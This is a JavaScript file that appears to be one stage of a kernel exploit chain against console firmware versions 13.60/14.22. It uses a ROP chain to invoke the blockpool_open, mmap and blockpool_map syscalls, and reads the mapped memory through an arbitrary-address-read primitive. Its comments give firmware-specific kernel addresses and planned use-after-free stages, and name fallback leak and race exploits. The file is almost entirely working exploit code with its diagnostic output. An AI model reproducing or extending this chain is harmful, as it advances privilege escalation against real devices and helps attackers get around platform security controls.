// Finding 1 (blockpool) — F1-A: non-destructive ABI + geometry proof.
//
// Confirms the open->mmap->map pipeline and that the reservation is a live,
// CPU-writable DMEM mapping. NO split / unmap / free yet (that is F1-B), so this
// cannot touch freed memory and cannot alias — it only proves the plumbing.
//
// ABI (14.22/finding1-blockpool-analysis.md, firmware-stable 13.60/14.22):
//   fd   = blockpool_open(0)                       -> returns an fd (td_retval)
//   base = mmap(0, N, RW, MAP_SHARED, fd, 0)       -> OBJT_BLOCKPOOL reservation, offset 0
//          blockpool_map(base, 0x10000, RW, 0, 0)  -> bind pool slot 0 at base (by addr)
//
// Runtime dataflow uses the generalized rop.js forwarding (open.fd -> mmap arg4;
// mmap.base -> map arg0). poc_main reports the three return values, then (ONLY if
// map succeeded) reads the page via the AAR to prove it is backed + CPU-readable.
// No page WRITE yet: an unbacked reservation page would fault the chain if map
// failed, so writability is deferred to the next step once map_ret==0 is confirmed.
//
// Swap over payload.js. Fallbacks: dce_leak.js, dce_race.js, dce_reuse.js.

const SYS_BLOCKPOOL_OPEN = 0x28d; // 653
const SYS_BLOCKPOOL_MAP = 0x28e; // 654
const SYS_MMAP = 0x1dd; // 477
// PROT_READ/PROT_WRITE and MAP_SHARED are defined in core.js — do not redeclare.
// blockpool fo_mmap (0x80bbc3c6) requires (prot & maxprot) >= 0x33 = CPU R/W (0x3) +
// GPU R/W (0x30) — DMEM is GPU-shared, so the GPU prot bits are mandatory.
const PROT_GPU_READ = 0x10;
const PROT_GPU_WRITE = 0x20;
const PROT_RW = PROT_READ | PROT_WRITE | PROT_GPU_READ | PROT_GPU_WRITE; // 0x33
// blockpool fo_mmap (0x80bbc360) requires size 2 MiB-aligned (bits 0..20 zero) on the
// non-MAP_FIXED path, MAP_SHARED, and foff==0 (which also forces entry->offset=0).
const RES_N = 0x200000n; // 2 MiB reservation (32 x 64 KiB slots) — room for F1-B split
const BLOCK_LEN = 0x10000n; // one 64 KiB pool block

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let bp = null;

function poc_run() {
  const t = native_context.targets;

  const open = poc_syscall(SYS_BLOCKPOOL_OPEN, [0]);
  // fd (arg4 / r8) and base (arg0 / rdi) are patched in at runtime by forwarding.
  const mmap = poc_syscall(SYS_MMAP, [0, RES_N, PROT_RW, MAP_SHARED, 0, 0]);
  const map = poc_syscall(SYS_BLOCKPOOL_MAP, [0, BLOCK_LEN, PROT_RW, 0, 0]);

  open.forward = [{ to: mmap, arg: 4 }];
  mmap.forward = [{ to: map, arg: 0 }];

  // slots: 0 getpid, 1 open(fd), 2 mmap(base), 3 map(ret)
  bp = { open_slot: 1, mmap_slot: 2, map_slot: 3 };
  return [open, mmap, map];
}

function res32(i) {
  return stage_view.getInt32(RESULT_OFF + i * 8, true);
}

function res64(i) {
  const lo = stage_view.getUint32(RESULT_OFF + i * 8, true);
  const hi = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true);
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!bp) {
    beacon('BP', 'state missing');
    flush_beacons();
    return;
  }
  const fd = res32(bp.open_slot);
  const base = res64(bp.mmap_slot);
  const map_ret = res32(bp.map_slot);
  beacon('BP', `open_fd=${fd} mmap_base=0x${base.toString(16)} map_ret=${map_ret}`);
  flush_beacons();

  const canonical = base !== 0n && base !== 0xffffffffffffffffn && base >> 48n === 0n;
  if (!canonical) {
    beacon('BP', `mmap failed or non-canonical base (errno ${res32(bp.mmap_slot)}); stopping before read`);
    flush_beacons();
    return;
  }

  if (map_ret !== 0) {
    beacon('BP', `map failed (ret ${map_ret}); not touching the page. open/mmap ABI ${base ? 'ok' : 'suspect'}`);
    flush_beacons();
    return;
  }

  // map succeeded -> the page is backed by pool slot 0. Read it via the AAR to prove
  // it is CPU-readable (and dump initial content). Writability is the next step.
  let q0, q1, q2;
  try {
    q0 = read64(base);
    q1 = read64(base + 0x8n);
    q2 = read64(base + 0x10n);
  } catch (e) {
    beacon('BP', `read64(base) threw: ${String((e && e.message) || e).slice(0, 60)} — page not CPU-readable`);
    flush_beacons();
    return;
  }
  beacon('BP', `page[0]=0x${q0.toString(16)} page[8]=0x${q1.toString(16)} page[16]=0x${q2.toString(16)}`);
  beacon('BP', `verdict map_ok=1 readable=1 base=0x${base.toString(16)} — open/mmap/map pipeline works`);
  flush_beacons();
}
